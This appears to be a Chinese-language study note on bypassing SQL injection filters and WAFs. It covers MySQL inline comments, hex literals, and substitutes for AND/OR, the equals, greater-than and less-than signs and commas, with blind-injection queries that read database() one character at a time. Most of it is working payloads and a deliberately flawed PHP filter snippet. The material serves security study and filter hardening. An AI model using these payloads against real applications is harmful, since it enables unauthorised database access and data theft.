
# 绕过手法拓展

## 内联注释绕过
**内联注释绕过**（Inline Comment Bypass，在 MySQL 官方文档中称为**可执行注释**或**条件执行注释**）本质上是利用 **解析差异（Parser Differential）**：前置的弱过滤器或正则表达式把注释标记当成无害文本忽略、误删或打断了关键字匹配，而后端的 MySQL 数据库引擎却会剥离注释外壳，**把其中的内容作为正常 SQL 代码解析执行**。

==这项特性属于 **MySQL（及兼容分支如 MariaDB）特有语法**，并非标准 ANSI SQL。==



==语法机制与版本判断规则==

MySQL 中的多行注释分为三种形态，解析器对它们的处理截然不同：

|**注释形态**|**示例**|**MySQL 解析行为**|**适用环境**|
|---|---|---|---|
|普通多行注释|`/* comment */`|完全忽略，视作**词法分隔符**（类似空格）|所有主流关系型数据库|
|无版本内联注释|`/*! SELECT */`|剥离外壳，**所有版本均执行**内部代码|仅 MySQL / MariaDB|
|带版本内联注释|`/*!50000 SELECT */`|仅当**注释版本号小于或等于当前实例版本号**时执行，否则视作普通注释跳过|仅 MySQL / MariaDB|



### 版本号编码方式

紧跟在 `/*!` 后的数字通常为 **5 位数字**（`Mmmrr`：1 位主版本 + 2 位次版本 + 2 位修订版本），例如 `50000` 表示 `5.0.0`，`50735` 表示 `5.7.35`，`80032` 表示 `8.0.32`（部分新分支或扩展场景也可见 6 位写法，如 MariaDB 10.x 系列常出现高于常规 MySQL 的数字）。

例：
```
-- 假设目标数据库为 MySQL 8.0.32（对应版本编码 80032）
SELECT 1 /*!50000 + 1 */;   -- 50000 小于或等于 80032：内部代码执行，结果为 2
SELECT 1 /*!80040 + 1 */;   -- 80040 大于 80032：作为普通注释忽略，结果为 1
SELECT 1 /*!99999*/ + 1;    -- 注释块被跳过，等价于空格分隔，结果为 2
```


>**重要词法细节**：`/*!` 与版本号之间**不能有空格**。如果写成 `/*! 50000 SELECT */`，`/*!` 后紧跟空白符，MySQL 会把它判定为“无版本号内联注释”，进而尝试直接执行 `50000 SELECT`，最终触发语法错误




### 1. 关键字包裹绕过（针对直接剔除注释或显式特征）

如果过滤器只匹配显式的关键字上下文，或者在正则检查前错误地把 `/*...*/` 整体当作无害注释剥离，直接将关键字包进内联注释就能穿透检测：

例：
```
/*!UNION*/ /*!SELECT*/ 1, 2, 3
/*!50000UNION*/ /*!50000SELECT*/ 1, 2, 3
```

当使用 `/*!50000...*/` 这类带版本号写法时，还可以顺带探测或适配目标数据库版本。




### 2. 替代空白分隔符（针对 `\s+` 类规则）

很多早期规则假设 SQL 关键字之间必须存在空格或换行，例如正则 `union\s+select`。但在 MySQL 词法分析中，注释块本身就能充当 Token 分隔符（等价于空白）：

例：
```
UNION/*!*/SELECT 1, 2, 3
UNION/*!50000*/SELECT 1, 2, 3
SELECT/**/id/**/FROM/**/users
```

这种写法没有连续空白符，直接打穿了依赖空格定界的规则




### 3. 高版本号“占位注释”干扰特征匹配

如果防御方在规则里硬编码剔除了常见的 `/*!50000` 或 `/*!00000`，攻击者往往会换用任意**高于当前 MySQL 版本号**的数字（如 `/*!12345*/` 或 `/*!99999*/`）放在两个关键字之间：

例：
```
UNION/*!99999*/SELECT 1, 2, 3
UNION/*!12345*/SELECT 1, 2, 3
```

这些高版本号注释块在 MySQL 里不会被执行内部内容，但仍发挥了“分隔符”的作用，同时大幅增加了静态正则签名库的维护成本




### 4. 复合混淆（结合编码、大小写与特殊字符）

真实场景中，内联注释很少单独出现，通常会与其他绕过技术叠加，专门攻击“解析顺序不一致”：

- **编码差**：如 `%2f%2a%2150000SELECT%2a%2f` 或双重 URL 编码。如果网关仅解码一次而后端业务框架解码两次，第一层防线看到的只是普通符号串。
    
- **大小写与换行混合**：如 `/*!50000uNiOn*/` 或在 `/*!` 内部插入换行/制表符，干扰未做规范化（Normalization）的单行正则。
    
- **跨方言混淆**：需要注意 `/*!...*/` 只在 MySQL/MariaDB 有效；在 PostgreSQL、SQL Server、Oracle、SQLite 中它只是普通注释。




例：
![](20261221_163831.jpg)









## Hex编码绕过
**Hex（十六进制）编码绕过**本质上利用了**解析差异（Parser Differential）**：**应用层或 WAF（Web 应用防火墙）把输入当作普通的数字/字母文本进行检查，而底层数据库引擎却把它当作编码后的字节序列或字符串常量来还原执行。**


当过滤逻辑只做明文黑名单匹配（例如拦截 `'admin'`、`'users'`、`'`、`"`）而没有理解数据库语法语义，且后端存在**未参数化的 SQL 拼接**时，攻击者就可能借此绕过过滤



#### 编码与解析原理（以 MySQL 为例）
在 ASCII / UTF-8 编码下，每个英文字符对应一个字节（两位十六进制数）。例如，字符串 `admin` 的转换过程如下：

例：
```
字符：   a     d     m     i     n
十进制： 97    100   109   105   110
十六进制：61    64    6d    69    6e
组合结果：0x61646d696e
```


在未做参数化的拼接 SQL 中，如果原本的查询逻辑是：

例：
```
-- 正常语义：按用户名查询
SELECT id, role FROM accounts WHERE username = 'admin';
```


如果防御方过滤了单引号 `'` 或敏感词明文 `admin`，但语句位置**允许传入字面量**（如无引号包裹的拼接或已逃逸出引号上下文），将其替换为 Hex 写法后：

例：
```
-- 绕过检测：全程不包含单引号和 "admin" 明文
SELECT id, role FROM accounts WHERE username = 0x61646d696e;
```

对 WAF 的普通正则来说，这只是一串以 `0x` 开头的合法字母与数字；但 MySQL 在字符串上下文中解析时，会把 `0x61646d696e` 视作对应的二进制字符串并参与等值匹配。




### ==常见的 Hex 表达形式==
- **`0x` 前缀字面量**：如 `0x61646d696e`。最大特点是**不需要引号**，在 MySQL 中如果出现奇数位十六进制数字，底层通常会在高位自动补零处理；但在部分严格模式或不同数据库中表现不一致。
    
- **`X'...'` / `x'...'` 标准 SQL 语法**：如 `X'61646d696e'`。引号内必须是**偶数位**十六进制字符，否则通常直接报语法错误。因为自带单引号，在**单引号已被过滤**的场景下失效，但仍可绕过单纯针对敏感词明文的黑名单。
    
- **函数还原形式**：如 `UNHEX('61646d696e')`、`CAST(0x61646d696e AS CHAR)` 或 `CONVERT(0x61646d696e USING utf8mb4)`。在 MySQL 中，裸写的 `0x...` 与普通字符串比较时，通常按二进制字节逐位比对（**区分大小写**），而列的 Collation 往往是大小写不敏感的；显式转换字符集可让它沿用目标字段的排序规则，也常用来规避字符集不一致导致的匹配失败。






==不同数据库的解析差异==


|**数据库**|**是否支持 0x... 直接当字符串**|**常见等价写法与注意事项**|
|---|---|---|
|**MySQL / MariaDB**|是（按二进制字符串上下文解析）|支持 `0x...`、`X'...'`、`UNHEX()`；若包含中文等非 ASCII 字符，需使用对应字符集（如 UTF-8）的字节流|
|**SQL Server**|否（类型为 `varbinary`）|常规查询需显式 `CAST(0x... AS VARCHAR)`；**重点审计动态 SQL**：将 Hex 赋值给 `VARCHAR` 变量后传给 `EXEC()` 会被二次解析|
|**PostgreSQL**|否（不识别 `0x` 字面量）|常见转义串 `E'\x61...'` 或 `convert_from(decode('61646d696e', 'hex'), 'UTF8')`，因涉及引号和函数调用，绕过门槛更高|
|**Oracle**|否|常见 `HEXTORAW('61646d696e')` 配合 `UTL_RAW.CAST_TO_VARCHAR2(...)` 转换|
|**SQLite**|否（`X'...'` 为 `BLOB` 类型）|受严格存储类差异影响，`TEXT` 列直接与 `BLOB` 比较通常不匹配，通常需要 `CAST(X'...' AS TEXT)`|





例：
![](20261221_170234.jpg)











## 逻辑运算符过滤绕过
针对逻辑运算符（如 `AND`、`OR`、`NOT`、`XOR`）的拦截，本质上是应用层过滤规则或 WAF（Web 应用防火墙）与后端数据库词法/语法解析器之间的**理解差异**导致的。



### 1. 等价符号替换
许多早期正则或黑名单规则只拦截了英文关键字 `and`、`or`，而忽略了数据库支持的符号运算符。


|**原始运算符**|**替代写法**|**主要支持数据库**|**关键注意事项**|
|---|---|---|---|
|`AND`|`&&`|**MySQL**|在 HTTP/URL 传输中，**必须**编码为 `%26%26`，否则 `&` 会被 Web 框架解析为参数分隔符。PostgreSQL（`&&` 表示范围/数组重叠）、Oracle、SQL Server、SQLite 不支持将其作为逻辑与。|
|`OR`|`||`|
|`NOT`|`!`|**MySQL**|例如 `!0` 返回 `1`；优先级受 MySQL `HIGH_NOT_PRECEDENCE` 模式影响。|
|`AND` / `OR`|`&` / `|`/`^`|**MySQL / PostgreSQL 等**|


例：
```
-- 原语句（被拦截）
SELECT * FROM users WHERE id = 1 AND 1=1;

-- URL 中使用 %26%26 替换 AND
?id=1%20%26%26%201=1
-- 后端收到并解码后执行：
SELECT * FROM users WHERE id = 1 && 1=1;
```



![](20261221_171512.jpg)






### 2. 关键字变形与双写绕过
这类手法利用的是过滤代码在**匹配精度**或**替换逻辑**上的缺陷

- **大小写混合**：`And`、`aNd`、`Or`、`oR`。针对未使用忽略大小写标志（如正则漏写 `/i`）或直接使用区分大小写字符串匹配的规则。
    
- **双写（复写）绕过**：`anandd`、`oorr`、`xoxorr`。**前提条件**是后端执行了“将关键字替换为空”且**非递归**的操作。


例：
```
// 缺陷代码示例：只执行一次空替换
$id = str_ireplace('and', '', $_GET['id']);
// 输入: 1 anandd 1=1  --> 剔除中间的 and 后拼接为: 1 and 1=1
```





### 3. 编码与字符层绕过

当 WAF、Web 容器（Nginx/IIS/Tomcat）、应用代码与数据库之间的**解码次数或字符集不一致**时，编码会造成语义绕过。

- **URL 编码 / 双重 URL 编码**：
    
    - 单次编码：`and` → `%61%6e%64`，`or` → `%6f%72`。
        
    - 双重编码：如 `%2561%256e%2564`。若 WAF 只做一次解码检查，而后端应用又额外调用了一次 `urldecode()`，关键字会在检测结束后才被还原。
        
- **空白符与括号边界破坏**：很多规则会写成匹配带空格的 `and` 或正则 `\band\b`。
    
    - **括号紧凑拼接**：`id=1'and(1=1)and'1'='1` 或 `id=(1)and(1)`（去掉空格，使依赖空格边界的规则失效）。
        
    - **空白符替代**：用 `%09`（Tab）、`%0a`（换行 LF）、`%0d`（回车 CR）、`%0c`（换页 FF）、`%0b`（垂直制表 VT，MySQL 通常支持）代替普通空格 `%20`。
        
- **常见误区辨析**：十六进制编码（如 `0x616e64`）或 `CHAR()` 函数**不能**直接用来代替 SQL 语句中的逻辑运算符 `AND` / `OR`。数据库会将其解析为**字符串数据值**而非 SQL 语法关键字（除非目标本身存在二次拼接并执行动态 SQL 的逻辑）。






### 4. 注释符混淆（重点关注 MySQL 内联注释）


**==（略，与文章前半部分的“内联注释绕过”技巧相同）==**







### 5. 逻辑等价变换与“无 `AND`/`OR`”构造

即使 `AND`、`OR`、`&&`、`||` 全部被严格封禁，攻击者仍可能利用 SQL 表达式的逻辑等价性构造判断条件（多见于布尔盲注或时间盲注场景）。


1. ==利用 `XOR`（异或）替代==

很多规则封杀了 `AND`/`OR`，却容易漏掉 `XOR`。在 MySQL 中，异或的真值规律为：**同假异真**（`TRUE XOR TRUE = 0`，`TRUE XOR FALSE = 1`）。


例：
```
-- 当 id=1 存在且条件为真时，整体为假(0)；条件为假时，整体为真(1)
SELECT * FROM users WHERE id = 1 XOR (1=1);
SELECT * FROM users WHERE id = 1 XOR (SUBSTRING(version(),1,1)='8');
```





2. ==德摩根定律（单边封禁时）==
- **仅封禁 `AND`**：用 `NOT (NOT A OR NOT B)` 等价替代 `A AND B`。
    
- **仅封禁 `OR`**：用 `NOT (NOT A AND NOT B)` 等价替代 `A OR B`。





3. ==算术运算与条件函数替代==

在将布尔结果隐式视为 `1`/`0` 的数据库（如 MySQL）中，甚至可以完全不用逻辑运算符：

在将布尔结果隐式视为 `1`/`0` 的数据库（如 MySQL）中，甚至可以完全不用逻辑运算符：

- **模拟 `A AND B`**：`(A) * (B)` —— 只有两者都为 `1` 时结果才为 `1`，否则为 `0`。
    
- **模拟 `A OR B`**：`(A) + (B)` —— 任意一个为 `1` 时结果即大于 `0`（真）。
    
- **条件分支替代**（跨库适用性更高）：

例：
```
-- 用 CASE WHEN（标准 SQL，通用性强）替代逻辑判断
SELECT * FROM users WHERE id = CASE WHEN (1=1) THEN 1 ELSE 0 END;

-- MySQL 中常用 IF() 函数结合盲注
SELECT * FROM users WHERE id = 1 * IF(1=1, 1, 0);
```






4. ==结构级替代==

例：
```
- 借助 `UNION SELECT`、子查询或 `WHERE` 之外的 `HAVING`、`ORDER BY` 表达式触发预期逻辑，绕过针对单一 `WHERE` 条件拼接的正则规则。
```










## 等于号过滤绕过
”等于号（`=`）过滤绕过”的核心前提是：**SQL 语言拥有极高的语法等价性**。即使 WAF 或黑名单逻辑彻底拦截了 `=` 字符，攻击者依然可以通过其他运算符、集合表达式、模式匹配、字符串函数或算术/位运算，在语义上完全替代相等判断。



### 集合与成员匹配：`IN` 运算符
`IN` 是绕过 `=` 过滤最直观、兼容性也最好的一种写法，几乎通用于 MySQL、PostgreSQL、SQL Server、Oracle 和 SQLite。

例：
```
-- 原始写法
SELECT * FROM users WHERE username = 'admin' AND id = 1;

-- 绕过写法
SELECT * FROM users WHERE username IN ('admin') AND id IN (1);
```

- **特点**：语法简洁，不依赖特定数据库函数，既支持数值也支持字符串。
    
- **边界情况**：与 `=` 一样，`IN` 对 `NULL` 的比较结果仍是 `UNKNOWN`（不会匹配 `NULL` 行）。



例：
![](20261221_175320.jpg)







### 模式匹配与正则表达式


#### ==1. `LIKE` / `ILIKE`==

在不包含通配符（`%` 和 `_`）时，`LIKE` 在绝大多数情况下等价于精确匹配：

例：
```
SELECT * FROM users WHERE username LIKE 'admin';
```

- **注意通配符陷阱**：如果待匹配值本身包含 `%` 或 `_`，会被解释为通配符导致误匹配，需要转义。
    
- **大小写与方言差异**：PostgreSQL 的 `LIKE` 默认区分大小写（不区分大小写需用 `ILIKE`）；MySQL 则取决于字段的排序规则（collation）；SQLite 的 `LIKE` 默认对 ASCII 字符不区分大小写。
    
- **尾随空格差异**：在部分 MySQL `PAD SPACE` 排序规则下，`'a' = 'a '` 判定为真，但 `LIKE` 逐字符比较，`'a' LIKE 'a '` 通常判定为假。



例：
![](20261221_174313.jpg)





#### ==2. 正则表达式（`REGEXP` / `RLIKE` / `~` / `REGEXP_LIKE`）==

利用正则表达式配合首尾锚点 `^` 和 `$`，可以实现严格的精确匹配：

例：
```
-- MySQL
SELECT * FROM users WHERE username REGEXP '^admin$';
-- 或使用等价关键字 RLIKE
SELECT * FROM users WHERE username RLIKE '^admin$';

-- Oracle / MySQL 8.0+ / PostgreSQL
SELECT * FROM users WHERE REGEXP_LIKE(username, '^admin$');

-- PostgreSQL 运算符写法
SELECT * FROM users WHERE username ~ '^admin$';
```


- **要点**：必须加 `^` 和 `$` 锚点，否则 `REGEXP 'admin'` 会做子串匹配（例如同时命中 `'administrator'`）；若值内含 `.`、`+`、`?` 等正则元字符，也需转义。



例：
![](20261221_174425.jpg)









### 比较运算符组合

即使拦截了 `=`，如果放行了大于号（`>`）、小于号（`<`）或 `BETWEEN`，同样可以构造精确相等。



#### 1. `BETWEEN ... AND ...`

`BETWEEN` 表示闭区间，当上下界相同时就等价于 `=`：

例：
```
SELECT * FROM users WHERE id BETWEEN 1 AND 1;
SELECT * FROM users WHERE username BETWEEN 'admin' AND 'admin';
```




#### 2. 大于号与小于号组合

- **离散整数场景**（利用相邻整数夹逼）：

例：
```
SELECT * FROM users WHERE id > 0 AND id < 2;
```


**通用写法**（既不小于也不大于，适用于字符串、浮点数和整数）：

例：
```
SELECT * FROM users WHERE NOT (username > 'admin') AND NOT (username < 'admin');
-- 也可合并写为
SELECT * FROM users WHERE NOT (username > 'admin' OR username < 'admin');
```

如果 `username` 为 `NULL`，比较结果为 `UNKNOWN`，`NOT UNKNOWN` 依然为 `UNKNOWN`，不会误匹配 `NULL` 行。





#### 3. 不等号取反（仅限 `<>`）

- 如果规则是**单字符级过滤**（拦截任何包含 `=` 的输入），那么 `!=`、`<=`、`>=` 以及 MySQL 的空值安全等于 `<=>` 会一并被拦截。
    
- 此时不含 `=` 的标准不等号 `<>` 配合取反依然有效：

例：
```
SELECT * FROM users WHERE NOT (username <> 'admin');
```


例：
![](20261221_174700.jpg)









### 字符串比较函数
在布尔盲注或基于函数校验的场景中，字符串比较函数可以完全替代 `=`：


#### 1. `STRCMP()`（MySQL）

`STRCMP(str1, str2)` 在两字符串相等时返回 `0`，前者小返回 `-1`，前者大返回 `1`：

例：
```
-- 相等时 STRCMP 返回 0，取反后为 TRUE (1)
SELECT * FROM users WHERE NOT STRCMP(username, 'admin');

-- 或者配合 IN
SELECT * FROM users WHERE STRCMP(username, 'admin') IN (0);
```



#### 2. 查找函数 + 长度判断（通用思路）

像 `INSTR()`、`LOCATE()`、`POSITION()`（或 SQL Server 的 `CHARINDEX()`）本身只判断子串是否存在，但结合长度相等（`LENGTH` / `CHAR_LENGTH`）即可实现精确匹配：

例：
```
-- MySQL：确认位置非 0 且长度严格等于 5
SELECT * FROM users WHERE INSTR(username, 'admin') AND LENGTH(username) IN (5);
```

_(注：若在区分大小写或存在多字节字符的场景下，需留意 `BINARY` 与 `CHAR_LENGTH` / `LENGTH` 的字节数差异。)_





### 算术与位运算（主要用于 MySQL 数值判断）

在支持隐式数值布尔转换的数据库（如 MySQL、SQLite）中，可以用结果是否为 `0` 来判断相等：

例：
```
-- 减法判断：仅当 id 为 1 时结果为 0，NOT 0 为 TRUE
SELECT * FROM users WHERE NOT (id - 1);

-- 按位异或判断（MySQL）：相同数值异或结果为 0，NOT 0 为 TRUE
SELECT * FROM users WHERE NOT (id ^ 1);
```


- **两个关键局限**：
    
    1. **方言不兼容**：PostgreSQL 要求 `NOT` 作用于布尔类型，直接写 `NOT (id - 1)` 会报错；且在 PostgreSQL 中 `^` 表示**幂运算**而非异或。
        
    2. **隐式转换风险**：在 MySQL 中非数字字符串（如 `'abc'`）参与减法时会被隐式转为 `0`，用 `NOT (col - 0)` 会造成误匹配，因此这类写法主要针对数值字段。






### 解析层与规则层绕过（当过滤不是“全删 `=`”时）

实际防护中，有时过滤并非无条件拦截字符 `=`，而是基于脆弱的正则或解码时序缺陷，这会导致“不换语法也能过”：

例：
```
SELECT * FROM users WHERE id/**/=/**/1;
SELECT * FROM users WHERE (id)=(1);
```

- **编解码顺序错位**：若过滤层在 URL 解码前检查输入（或仅做一次解码而后端做二次解码），`%3D` 或 `%253D` 可能绕过检查并最终被解析为 `=`。
    
- **组合绕过技巧**：实战中过滤往往不止限制 `=`，常伴随单引号过滤。此时常将 `IN` 与十六进制或 `CHAR()` 函数组合使用（如 MySQL 中 `username IN (0x61646d696e)`）。





|**绕过类别**|**典型写法**|**适用类型**|**常见限制 / 注意点**|
|---|---|---|---|
|集合成员|`col IN ('admin')`|数值 / 字符串|兼容性最好，推荐最先了解|
|模糊匹配|`col LIKE 'admin'`|字符串|需防 `%`/`_` 通配符；注意大小写与尾随空格|
|正则匹配|`col REGEXP '^admin$'`|字符串|必须加 `^`、`$` 锚点；需转义正则元字符|
|闭区间|`col BETWEEN 1 AND 1`|数值 / 字符串|依赖排序规则（collation）|
|大小于组合|`NOT (col > x OR col < x)`|数值 / 字符串|若同时封禁 `>` 与 `<` 则失效|
|不等取反|`NOT (col <> x)`|数值 / 字符串|需放行 `<>`；`!=` 含 `=` 会被拦|
|比较函数|`NOT STRCMP(col, 'admin')`|字符串|主要用于 MySQL|
|算术/位运算|`NOT (id - 1)` / `NOT (id ^ 1)`|数值|强依赖方言，PostgreSQL 不适用|







## 大小于号过滤绕过
理解“大小于号过滤绕过”的核心价值在于看清一个事实：**基于黑名单拦截单个比较符号，很难真正阻断 SQL 注入，因为 SQL 语法本身提供了大量语义等价的比较、区间与数学函数**

在**布尔盲注**和**时间盲注**中，攻击者通常无法直接回显查询结果，只能逐字符猜测数据（例如库名、表名的 ASCII 码）。为了提高效率，常用**二分法**把候选范围对半切分，这时就会高频使用大于号和小于号来判断区间


例：
![](Pasted%20image%2020261221180331.png)



如图中在有序区间 `left` 到 `right` 里查找目标值 `6` 一样，每次与中间值 `mid`（`23`）比较大小，都能直接淘汰一半候选值。对可打印 ASCII 字符（32 到 126）而言，二分法通常只需 7 次判断就能定位一个字符。许多初级 WAF 或过滤脚本正是为了阻断这种特征，直接把输入中的大于号和小于号加入了黑名单。



以下示例均以 **MySQL** 常见语法为例，假设要比较的目标值为某字符的 ASCII 码（记为 `x`，例如 `ASCII(SUBSTRING(database(), 1, 1))`），比较阈值为 `64`：


|**绕过类别**|**核心函数 / 语法**|**替代的比较逻辑**|**关键注意点**|
|---|---|---|---|
|最值函数|`GREATEST()`、`LEAST()`|判断最大或最小值是否等于边界|需区分“严格大于/小于”与“包含等于”|
|闭区间范围|`BETWEEN ... AND ...`|直接划定数值上下界|属于闭区间，通常不依赖等于号或大小于号|
|字符串比较|`STRCMP()`|返回 `-1`、`0`、`1` 表示大小关系|默认按**字典序**而非数值大小比较|
|集合枚举|`IN (...)`、`=`|用集合划分半区间，或直接精确匹配|依然可做到二分查找的请求次数|
|模式匹配|`LIKE`、`REGEXP` / `RLIKE`|用前缀通配符或字符类区间 `[a-m]`|需留意默认大小写不敏感与通配符转义|
|数学与位运算|`SIGN()`、`SQRT()`、`LOG()`、`&`|判正负、判空值或逐位检测二进制位|无符号整数相减可能触发下溢报错|


#### ==1. `GREATEST()` 与 `LEAST()` 最值函数==

==`GREATEST(a, b)` 返回参数中的最大值，`LEAST(a, b)` 返回最小值==（MySQL、PostgreSQL、Oracle 及 SQL Server 2022+ 均支持；SQLite 中双参数形式的 `MAX(a, b)`、`MIN(a, b)` 起到类似作用）。

例：
```
-- 原始写法：判断是否严格大于 64
SELECT ASCII(SUBSTRING(database(), 1, 1)) > 64;

-- 严格大于 64（当 x 等于 64 时 GREATEST 返回 64，因此用不等于排除边界）
SELECT GREATEST(ASCII(SUBSTRING(database(), 1, 1)), 64) != 64;

-- 大于等于 64
SELECT GREATEST(ASCII(SUBSTRING(database(), 1, 1)), 64) = ASCII(SUBSTRING(database(), 1, 1));

-- 严格小于 64
SELECT LEAST(ASCII(SUBSTRING(database(), 1, 1)), 64) != 64;
```


>注：很多资料会把 `GREATEST(x, 64) = x` 直接等同于“大于 64”，实际上当 `x` 恰好等于 `64` 时该表达式同样为真，它等价的是**大于等于**；对整数而言，想表达严格大于也可以写成 `GREATEST(x, 65) = x`。另外，如果 `x` 为 `NULL`，MySQL 中 `GREATEST(NULL, 64)` 会返回 `NULL`，比较结果为假



例：
![](20261221_182205.jpg)






#### ==2. `BETWEEN ... AND ...` 区间判断==

`BETWEEN a AND b` 是 SQL 标准语法，表示闭区间判断（大于等于 `a` 且小于等于 `b`）。在已知数值范围（如标准 ASCII 为 0 到 127）时，完全不需要大小于号或等号：

例：
```
-- 非负整数且标准 ASCII 范围内，严格大于 64
SELECT ASCII(SUBSTRING(database(), 1, 1)) BETWEEN 65 AND 127;

-- 另一种写法：对 [0, 64] 取反
SELECT ASCII(SUBSTRING(database(), 1, 1)) NOT BETWEEN 0 AND 64;

-- 严格小于 64
SELECT ASCII(SUBSTRING(database(), 1, 1)) BETWEEN 0 AND 63;
```


例：
![](20261221_182345.jpg)





#### 3. `STRCMP()` 字符串比较函数（MySQL）

`STRCMP(expr1, expr2)` 会在两者相等时返回 `0`；第一个参数小于第二个时返回 `-1`；大于第二个时返回 `1`。

例：
```
-- 注意：不要直接传数字比较！先用 LPAD 左补零成等长字符串
SELECT STRCMP(LPAD(ASCII(SUBSTRING(database(), 1, 1)), 3, '0'), '064') = 1;  -- 大于 64
SELECT STRCMP(LPAD(ASCII(SUBSTRING(database(), 1, 1)), 3, '0'), '064') = -1; -- 小于 64

-- 也可以直接比较字符本身（配合 COLLATE 指定区分大小写的二进制排序规则）
SELECT STRCMP(SUBSTRING(database(), 1, 1) COLLATE utf8mb4_bin, 'a') = 1;
```


>注：`STRCMP` 按字符串**字典序**比较，而不是按数值大小比较。例如在 MySQL 中执行 `STRCMP(97, 100)`，参数会被转成 `'97'` 和 `'100'`，因为首位字符 `'9'` 大于 `'1'`，最终会错误地返回 `1`。使用 `LPAD(..., 3, '0')` 补齐位数后才能可靠地对比 ASCII 数值



#### 4. `IN` 集合与等号 `=`

逐个用 `=` 枚举可打印字符虽然最多需要约 95 次请求，但同样能绕过大小于号。更高效的方式是利用 `IN (...)` **直接把区间枚举成集合**：把 32 到 126 分成前半集合和后半集合，每次判断值是否在集合内，效率与常规二分法基本一致，甚至在 `=` 也被封禁时仍可工作。

例：
```
-- 单值精确匹配
SELECT ASCII(SUBSTRING(database(), 1, 1)) = 97;

-- 用集合实现区间二分（省略中间连续整数）
SELECT ASCII(SUBSTRING(database(), 1, 1)) IN (65, 66, 67, /* ... */ 126);
```



#### 5. `LIKE` 与 `REGEXP` / `RLIKE` 正则匹配

这种方法连 `ASCII()` 函数都可以省掉，直接操作字符本身：

例：
```
-- LIKE 前缀匹配（注意默认排序规则通常不区分大小写）
SELECT database() LIKE 'a%';

-- 显式区分大小写（注意：下划线 _ 和百分号 % 是 LIKE 通配符，匹配字面下划线需转义）
SELECT database() COLLATE utf8mb4_bin LIKE 'a%';

-- REGEXP 字符范围匹配，实现二分
SELECT SUBSTRING(database(), 1, 1) REGEXP '^[a-m]';

-- MySQL 8.0+ 推荐用 REGEXP_LIKE 的 'c' 参数显式指定区分大小写
SELECT REGEXP_LIKE(SUBSTRING(database(), 1, 1), '^[a-m]', 'c');
```



#### 6. 数学函数与按位运算

当上述比较关键字被一并拦截时，数值计算与位运算依然可以构造出等价的布尔判断：

例：
```
-- SIGN(n)：正数返回 1，零返回 0，负数返回 -1
SELECT SIGN(ASCII(SUBSTRING(database(), 1, 1)) - 64) = 1;   -- 严格大于 64
SELECT SIGN(ASCII(SUBSTRING(database(), 1, 1)) - 64) = -1;  -- 严格小于 64

-- SQRT(n)：MySQL 中负数开方返回 NULL，0 开方为 0（非 NULL）
SELECT SQRT(ASCII(SUBSTRING(database(), 1, 1)) - 64) IS NULL; -- 严格小于 64

-- LOG(n)：MySQL 中 0 和负数均返回 NULL
SELECT LOG(ASCII(SUBSTRING(database(), 1, 1)) - 64) IS NULL;  -- 小于等于 64

-- 按位与 &：逐位探测 7 位 ASCII 码（依次与 64, 32, 16, 8, 4, 2, 1 运算）
SELECT (ASCII(SUBSTRING(database(), 1, 1)) & 64) = 64;
```

其中**按位与 `&`** 在思路上尤为巧妙：不依赖任何区间排序，直接固定探测 7 个二进制位，用 7 次布尔判断即可拼回一个标准 ASCII 字符。另外，在严格 SQL 模式下，如果减法左侧本身是无符号整数列（如 `BIGINT UNSIGNED`），小减大可能会触发数值下溢报错，通常可借助 `CAST(x AS SIGNED)` 避免误报错（反之，在报错注入场景下这种异常本身也可能成为信息泄露渠道）









## 逗号过滤绕过
逗号（`,`）之所以常被纳入黑名单或 WAF 规则，是因为它在 `LIMIT` 分页、字符串截取函数、`UNION SELECT` 多列拼接和条件函数里频繁出现。但 SQL 语法本身存在大量等价表达，单纯过滤逗号往往很容易被原生关键字语法绕过（以下示例主要以 **MySQL** 为主，涉及跨数据库差异处会单独标注）



==常见逗号绕过速查==

|**常见场景**|**含逗号原写法**|**无逗号绕过写法**|**核心替代机制**|
|---|---|---|---|
|分页/逐行取数|`LIMIT 2, 1`|`LIMIT 1 OFFSET 2`|`OFFSET` 关键字|
|字符串截取|`SUBSTR(str, 1, 1)`|`SUBSTR(str FROM 1 FOR 1)`|`FROM ... FOR ...`|
|子串定位|`INSTR(str, 'a')`|`POSITION('a' IN str)`|`IN` 语法|
|前缀/正则盲注|`LEFT(str, 1) = 's'`|`str LIKE 's%'` 或 `str REGEXP '^s'`|模糊/正则匹配|
|多列联合查询|`UNION SELECT 1, 2, 3`|`UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c`|`JOIN` 派生表拼接列|
|条件分支判断|`IF(cond, a, b)`|`CASE WHEN cond THEN a ELSE b END`|标准条件表达式|
|构造字符串|`CHAR(97, 98, 99)`|`0x616263`|十六进制字面量|
|区间/枚举比较|`WHERE id IN (1, 2, 3)`|`WHERE id = 1 OR id = 2 OR id = 3` 或 `BETWEEN`|逻辑词/范围运算符|



#### 1. `LIMIT` 分页与逐行取数绕过：`OFFSET`

在盲注或报错注入中，逐条读取记录通常依赖 `LIMIT`。无逗号时可直接改用 `OFFSET` 关键字。

例：
```
-- 含逗号：跳过前 2 行，取 1 行
SELECT username FROM users LIMIT 2, 1;

-- 绕过写法：注意参数顺序与上面相反！
SELECT username FROM users LIMIT 1 OFFSET 2;
```


- **注**：`LIMIT x, y` 表示“跳过 x 行，取 y 行”；而 `LIMIT y OFFSET x` 表示“取 y 行，跳过 x 行”，两个数字的位置必须互换。
    
- **数据库差异**：MySQL、PostgreSQL 和 SQLite 均支持 `LIMIT ... OFFSET ...`；SQL Server（2012 及以上）通常使用 `ORDER BY id OFFSET 2 ROWS FETCH NEXT 1 ROWS ONLY`，同样不含逗号。


例：
![](20261221_201929.jpg)





#### ==2. 字符串截取与定位绕过：`FROM ... FOR ...`、`POSITION`、`LIKE`==

布尔盲注和时间盲注的核心是逐字符判断数据，常用 `SUBSTR`、`SUBSTRING`、`MID`、`LEFT` 等函数。这些函数都有无需逗号的等价形式。

例：
```
-- 1) FROM ... FOR ... 语法替代（MySQL 中 SUBSTR/SUBSTRING/MID 均支持）
SELECT SUBSTR(database() FROM 1 FOR 1);
SELECT SUBSTRING(database() FROM 1 FOR 1);
SELECT MID(database() FROM 1 FOR 1);

-- 2) 截取末尾 n 个字符（替代 RIGHT(str, 2)，MySQL 支持负偏移）
SELECT SUBSTR('abcdef' FROM -2);  -- 返回 'ef'

-- 3) 定位子串（替代需要逗号的 INSTR / LOCATE）
SELECT POSITION('a' IN database());

-- 4) 直接绕开截取函数：使用 LIKE 或 REGEXP / RLIKE
SELECT database() LIKE 's%';
SELECT database() LIKE BINARY 'S%';  -- MySQL 中区分大小写
SELECT database() REGEXP '^s';
```


